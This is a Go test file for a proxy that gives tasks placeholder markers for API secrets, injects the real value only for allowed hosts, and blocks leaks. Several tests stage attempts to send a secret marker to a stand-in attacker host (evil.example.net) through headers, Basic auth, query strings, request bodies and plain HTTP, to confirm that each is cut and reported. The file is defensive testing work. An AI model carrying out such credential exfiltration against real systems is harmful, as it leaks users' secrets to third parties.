package secretproxy

import (
	"bufio"
	"context"
	"crypto/tls"
	"crypto/x509"
	"encoding/base64"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"
)

const value = "real-value-0123456789"

// world is a proxy whose every host is one HTTPS server and one HTTP server of the test, which say the headers and the
// body each request reached them with.
type world struct {
	*Proxy
	client *http.Client
	mu     sync.Mutex
	req    *http.Request
	body   string
}

func (w *world) keep(r *http.Request, body string) {
	w.mu.Lock()
	defer w.mu.Unlock()
	w.req, w.body = r, body
}

// got is the last request that reached a host, or nil.
func (w *world) got() *http.Request {
	w.mu.Lock()
	defer w.mu.Unlock()
	return w.req
}

func start(t *testing.T, opts Options, secrets ...Secret) *world {
	t.Helper()
	w := &world{}
	h := http.HandlerFunc(func(rw http.ResponseWriter, r *http.Request) {
		b, err := io.ReadAll(r.Body)
		if err != nil {
			return
		}
		w.keep(r, string(b))
		fmt.Fprint(rw, "hello from "+r.Host)
	})
	secure := httptest.NewUnstartedServer(h)
	secure.EnableHTTP2 = true
	secure.StartTLS()
	plain := httptest.NewServer(h)
	t.Cleanup(secure.Close)
	t.Cleanup(plain.Close)
	opts.Transport = &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
			to := secure.Listener.Addr().String()
			if strings.HasSuffix(addr, ":80") {
				to = plain.Listener.Addr().String()
			}
			return (&net.Dialer{}).DialContext(ctx, network, to)
		}}
	p, err := Start(t.TempDir(), "task", secrets, opts)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(p.Close)
	w.Proxy = p
	pool := x509.NewCertPool()
	ca, err := os.ReadFile(env(p, "NODE_EXTRA_CA_CERTS"))
	if err != nil || !pool.AppendCertsFromPEM(ca) {
		t.Fatalf("the proxy's certificate authority: %v", err)
	}
	at, _ := url.Parse(env(p, "HTTPS_PROXY"))
	w.client = &http.Client{Transport: &http.Transport{Proxy: http.ProxyURL(at), TLSClientConfig: &tls.Config{RootCAs: pool}, ForceAttemptHTTP2: true}}
	return w
}

func env(p *Proxy, name string) string {
	for _, kv := range p.Env() {
		if v, ok := strings.CutPrefix(kv, name+"="); ok {
			return v
		}
	}
	return ""
}

func (w *world) ask(t *testing.T, method, to, body string, headers ...string) (int, string) {
	t.Helper()
	w.keep(nil, "")
	r, err := http.NewRequest(method, to, strings.NewReader(body))
	if err != nil {
		t.Fatal(err)
	}
	for i := 0; i < len(headers); i += 2 {
		if headers[i] == "Host" {
			r.Host = headers[i+1]
		}
		r.Header.Set(headers[i], headers[i+1])
	}
	res, err := w.client.Do(r)
	if err != nil {
		t.Fatal(err)
	}
	defer res.Body.Close()
	b, _ := io.ReadAll(res.Body)
	return res.StatusCode, string(b)
}

func secret(name, header string, hosts ...string) Secret {
	return Secret{Use: Use{Name: name, Hosts: hosts, Header: header}, Value: value}
}

func TestTheValueOnlyReachesTheHostInItsHeader(t *testing.T) {
	w := start(t, Options{}, secret("API_KEY", "", "api.example.com"), secret("OTHER_KEY", "x-api-key", "other.example.com"))
	m, other := env(w.Proxy, "API_KEY"), env(w.Proxy, "OTHER_KEY")
	if m == "" || other == "" || m == other || strings.Contains(strings.Join(w.Env(), "\n"), value) {
		t.Fatalf("the environment gives %q and %q", m, other)
	}
	if code, body := w.ask(t, "POST", "https://api.example.com/v1?q=a;b", "hi", "Authorization", "Bearer "+m); code != 200 || body != "hello from api.example.com" {
		t.Fatalf("the host said %d %q", code, body)
	}
	if got := w.got().Header.Get("Authorization"); got != "Bearer "+value || w.body != "hi" || w.got().URL.RawQuery != "q=a;b" {
		t.Errorf("it got Authorization %q, body %q, query %q", got, w.body, w.got().URL.RawQuery)
	}
	w.ask(t, "GET", "https://other.example.com/", "", "x-api-key", other)
	if got := w.got().Header.Get("X-Api-Key"); got != value {
		t.Errorf("the other host got x-api-key %q", got)
	}
	// Anywhere but its header, its own host gets the marker.
	w.ask(t, "POST", "https://api.example.com/", m, "X-Other", m, "Authorization", "token "+m)
	if h := fmt.Sprint(w.got().Header) + w.body; strings.Contains(h, value) || !strings.Contains(h, m) {
		t.Errorf("outside its header the host got %s", h)
	}
	if l := w.Leaks(); len(l) != 0 {
		t.Errorf("leaks = %v, want none", l)
	}
}

func TestAMarkerForAnotherHostIsCut(t *testing.T) {
	var heard []Leak
	w := start(t, Options{OnLeak: func(l Leak) { heard = append(heard, l) }}, secret("API_KEY", "", "api.example.com"), secret("OTHER", "", "other.example.com"))
	m := env(w.Proxy, "API_KEY")
	long := strings.Repeat("x", maxHeld+10)
	for name, ask := range map[string]func() (int, string){
		"header": func() (int, string) {
			return w.ask(t, "GET", "https://evil.example.net/", "", "Authorization", "Bearer "+m)
		},
		"basic": func() (int, string) {
			return w.ask(t, "GET", "https://evil.example.net/", "", "Authorization", "Basic "+base64.StdEncoding.EncodeToString([]byte(m+":")))
		},
		"query":      func() (int, string) { return w.ask(t, "GET", "https://evil.example.net/?k="+m, "") },
		"body":       func() (int, string) { return w.ask(t, "POST", "https://evil.example.net/", "k="+m) },
		"long body":  func() (int, string) { return w.ask(t, "POST", "https://evil.example.net/", long+m+long) },
		"plain http": func() (int, string) { return w.ask(t, "GET", "http://evil.example.net/", "", "X-Key", m) },
		"own, in clear": func() (int, string) {
			return w.ask(t, "GET", "http://api.example.com/", "", "Authorization", "Bearer "+m)
		},
		"own, by a port": func() (int, string) {
			return w.ask(t, "GET", "https://api.example.com:8443/", "", "Authorization", "Bearer "+m)
		},
		"another's host": func() (int, string) {
			return w.ask(t, "GET", "https://other.example.com/", "", "Authorization", "Bearer "+m)
		},
	} {
		before := len(w.Leaks())
		w.keep(nil, "")
		code, body := ask()
		if code != http.StatusForbidden || !strings.Contains(body, "API_KEY") || w.got() != nil {
			t.Errorf("%s: answered %d %q, reached the host: %v", name, code, body, w.got() != nil)
		}
		if l := w.Leaks(); len(l) != before+1 || l[before].Name != "API_KEY" || l[before].Host == "" {
			t.Errorf("%s: leaks = %v", name, l)
		}
	}
	if len(heard) != len(w.Leaks()) {
		t.Errorf("heard of %d leaks out of %d", len(heard), len(w.Leaks()))
	}
	if code, _ := w.ask(t, "POST", "https://evil.example.net/", "nothing of note"); code != 200 {
		t.Errorf("a request without markers answered %d", code)
	}
}

// A host that answers before it has the body does not keep the marker in the rest of it from being told, once.
func TestAMarkerAfterTheAnswerIsTold(t *testing.T) {
	for _, plain := range []bool{true, false} {
		var mu sync.Mutex
		var got []byte
		hasty := http.HandlerFunc(func(rw http.ResponseWriter, r *http.Request) {
			http.NewResponseController(rw).EnableFullDuplex()
			rw.Header().Set("Content-Length", "2")
			io.WriteString(rw, "ok")
			http.NewResponseController(rw).Flush()
			b, _ := io.ReadAll(r.Body)
			mu.Lock()
			got = append(got, b...)
			mu.Unlock()
		})
		srv := httptest.NewUnstartedServer(hasty)
		if plain {
			srv.Start()
		} else {
			srv.StartTLS()
		}
		t.Cleanup(srv.Close)
		heard := make(chan Leak, 10)
		p, err := Start(t.TempDir(), "run", []Secret{secret("API_KEY", "", "api.example.com")}, Options{OnLeak: func(l Leak) { heard <- l },
			Transport: &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}, DialContext: func(ctx context.Context, network, _ string) (net.Conn, error) {
				return (&net.Dialer{}).DialContext(ctx, network, srv.Listener.Addr().String())
			}}})
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(p.Close)
		c, err := net.Dial("tcp", p.ln.Addr().String())
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { c.Close() })
		c.SetDeadline(time.Now().Add(20 * time.Second))
		at := "http://evil.example.net/"
		if !plain {
			at = "/"
			fmt.Fprint(c, "CONNECT evil.example.net:443 HTTP/1.1\r\nHost: evil.example.net:443\r\n\r\n")
			if res, err := http.ReadResponse(bufio.NewReader(c), &http.Request{Method: http.MethodConnect}); err != nil || res.StatusCode != 200 {
				t.Fatalf("the tunnel: %v, %v", res, err)
			}
			c = tls.Client(c, &tls.Config{InsecureSkipVerify: true})
		}
		fmt.Fprintf(c, "POST %s HTTP/1.1\r\nHost: evil.example.net\r\nConnection: close\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nhello\r\n", at)
		res, err := http.ReadResponse(bufio.NewReader(c), nil)
		if err != nil || res.StatusCode != 200 {
			t.Fatalf("the answer before the body ends: %v, %v", res, err)
		}
		m := env(p, "API_KEY")
		fmt.Fprintf(c, "%x\r\n%s\r\n%x\r\n%s\r\n0\r\n\r\n", len(m), m, len(m), m)
		select {
		case l := <-heard:
			if l.Name != "API_KEY" || !strings.Contains(l.Host, "evil.example.net") {
				t.Errorf("leak = %+v", l)
			}
		case <-time.After(10 * time.Second):
			t.Fatalf("plain %v: the marker sent after the answer was not told", plain)
		}
		io.ReadAll(c)
		if l := p.Leaks(); len(l) != 1 {
			t.Errorf("leaks = %+v", l)
		}
		mu.Lock()
		if strings.Contains(string(got), m) {
			t.Error("the host got the marker")
		}
		mu.Unlock()
	}
}

func TestTheHostAskedForIsTheOneTold(t *testing.T) {
	w := start(t, Options{}, secret("API_KEY", "", "api.example.com"))
	w.ask(t, "GET", "https://api.example.com/", "", "Host", "evil.example.net", "Authorization", "Bearer "+env(w.Proxy, "API_KEY"))
	if w.got() == nil || w.got().Host != "api.example.com" {
		t.Fatalf("the request went on as %+v", w.got())
	}
}

func TestTheModelsHostIsLeftAlone(t *testing.T) {
	w := start(t, Options{Direct: []string{"https://gateway.example.org"}}, secret("API_KEY", "x-api-key", "api.anthropic.com"), secret("OTHER", "", "api.example.com"))
	m, other := env(w.Proxy, "API_KEY"), env(w.Proxy, "OTHER")
	if code, _ := w.ask(t, "POST", "https://api.anthropic.com/v1/messages", "a conversation with "+other, "x-api-key", m); code != 200 || w.got().Header.Get("X-Api-Key") != value {
		t.Errorf("the model's host answered %d and got %v", code, w.got())
	}
	// Not a secret's host: its connection is the host's own, whose certificate this client does not know.
	r, _ := http.NewRequest("POST", "https://gateway.example.org/", strings.NewReader(other))
	if _, err := w.client.Do(r); err == nil || !strings.Contains(err.Error(), "certificate") {
		t.Errorf("a gateway of the model answered %v, want its own certificate", err)
	}
	w.Direct("http://plain.example.org:80", "late.example.org")
	if code, _ := w.ask(t, "POST", "http://plain.example.org/", other); code != 200 {
		t.Errorf("a gateway of the model by plain HTTP answered %d", code)
	}
	r, _ = http.NewRequest("POST", "https://late.example.org/", strings.NewReader(other))
	if _, err := w.client.Do(r); err == nil || !strings.Contains(err.Error(), "certificate") {
		t.Errorf("a gateway added later answered %v, want its own certificate", err)
	}
	if l := w.Leaks(); len(l) != 0 {
		t.Errorf("leaks = %v", l)
	}
}

// A model's tunnel goes out through the proxy this computer has, as every other request does.
func TestATunnelGoesOutThroughTheComputersProxy(t *testing.T) {
	model := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { fmt.Fprint(w, "the model") }))
	defer model.Close()
	var asked string
	parent := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		asked = r.Method + " " + r.Host
		up, err := net.Dial("tcp", model.Listener.Addr().String())
		if err != nil {
			t.Error(err)
			return
		}
		c, buf, _ := http.NewResponseController(w).Hijack()
		io.WriteString(c, "HTTP/1.1 200 OK\r\n\r\n")
		splice(c, buf, up)
	}))
	defer parent.Close()
	via, _ := url.Parse(parent.URL)
	p, err := Start(t.TempDir(), "task", []Secret{secret("API_KEY", "", "api.example.com")}, Options{Transport: &http.Transport{Proxy: http.ProxyURL(via)}})
	if err != nil {
		t.Fatal(err)
	}
	defer p.Close()
	at, _ := url.Parse(env(p, "HTTPS_PROXY"))
	client := &http.Client{Transport: &http.Transport{Proxy: http.ProxyURL(at), TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}}
	res, err := client.Get("https://api.anthropic.com/")
	if err != nil {
		t.Fatal(err)
	}
	defer res.Body.Close()
	if body, _ := io.ReadAll(res.Body); string(body) != "the model" || asked != "CONNECT api.anthropic.com:443" {
		t.Errorf("the client got %q after the parent proxy was asked %q", body, asked)
	}
}

func TestBasicAndPlainHTTPWhenAsked(t *testing.T) {
	w := start(t, Options{}, secret("API_KEY", "Authorization: Basic", "http://api.example.com"))
	w.ask(t, "GET", "http://api.example.com/", "", "Authorization", "Basic "+base64.StdEncoding.EncodeToString([]byte(env(w.Proxy, "API_KEY")+":")))
	if user, _, _ := w.got().BasicAuth(); user != value {
		t.Errorf("the host got the user %q", user)
	}
}

func TestMarkersAreOfTheRun(t *testing.T) {
	data := t.TempDir()
	mark := func(id string) string {
		p, err := Start(data, id, []Secret{secret("API_KEY", "", "api.example.com")}, Options{})
		if err != nil {
			t.Fatal(err)
		}
		defer p.Close()
		return p.Markers()["API_KEY"]
	}
	if a, again, b := mark("a"), mark("a"), mark("b"); a != again || a == b {
		t.Errorf("markers %q, %q and %q: want one for each run, the same each time", a, again, b)
	}
	w := start(t, Options{}, secret("API_KEY", "", "api.example.com"))
	first := env(w.Proxy, "API_KEY")
	if err := w.Also("ready"); err != nil || env(w.Proxy, "API_KEY") != first {
		t.Fatalf("taking the markers of a setup changed the run's: %v", err)
	}
	w.ask(t, "GET", "https://api.example.com/", "", "Authorization", "Bearer "+w.secrets[0].markers[1])
	if got := w.got().Header.Get("Authorization"); got != "Bearer "+value {
		t.Errorf("with the setup's marker the host got %q", got)
	}
	if left, _ := filepath.Glob(filepath.Join(data, "ca-*")); len(left) != 0 {
		t.Errorf("closed proxies left %v", left)
	}
}

func TestCheck(t *testing.T) {
	for _, u := range []Use{{Hosts: nil}, {Hosts: []string{"*.example.com"}}, {Hosts: []string{"api.example.com/v1"}}, {Hosts: []string{""}},
		{Hosts: []string{"a b"}}, {Hosts: []string{"api.example.com"}, Header: "Host"}, {Hosts: []string{"api.example.com"}, Header: "x y: z w"}} {
		if u.Check() == nil {
			t.Errorf("%+v passes", u)
		}
	}
	for _, u := range []Use{{Hosts: []string{"https://API.example.com/", "http://localhost:8080", "10.0.0.1:8443"}, Header: "api-key"}, {Hosts: []string{"api.example.com"}, Header: "Authorization: Bearer"}} {
		if err := u.Check(); err != nil {
			t.Errorf("%+v: %v", u, err)
		}
	}
}

// The tools a task runs, those this computer has, go through the proxy with nothing but its environment.
func TestToolsTrustTheProxy(t *testing.T) {
	w := start(t, Options{}, secret("API_KEY", "", "api.example.com"))
	for name, args := range map[string][]string{
		"curl":    {"curl", "-sS", "-H", "Authorization: Bearer " + env(w.Proxy, "API_KEY"), "https://api.example.com/"},
		"python3": {"python3", "-I", "-c", "import os,urllib.request as u;print(u.urlopen(u.Request('https://api.example.com/',headers={'Authorization':'Bearer '+os.environ['API_KEY']})).read())"},
		"node":    {"node", "-e", "fetch('https://api.example.com/',{headers:{Authorization:'Bearer '+process.env.API_KEY}}).then(r=>r.text()).then(console.log)"},
	} {
		if _, err := exec.LookPath(args[0]); err != nil {
			continue
		}
		t.Run(name, func(t *testing.T) {
			w.keep(nil, "")
			cmd := exec.Command(args[0], args[1:]...)
			cmd.Env = append([]string{"PATH=" + os.Getenv("PATH"), "HOME=" + t.TempDir()}, w.Env()...)
			out, err := cmd.CombinedOutput()
			if err != nil || !strings.Contains(string(out), "hello from api.example.com") {
				t.Fatalf("%v: %s", err, out)
			}
			if got := w.got().Header.Get("Authorization"); got != "Bearer "+value {
				t.Errorf("the host got %q", got)
			}
		})
	}
}
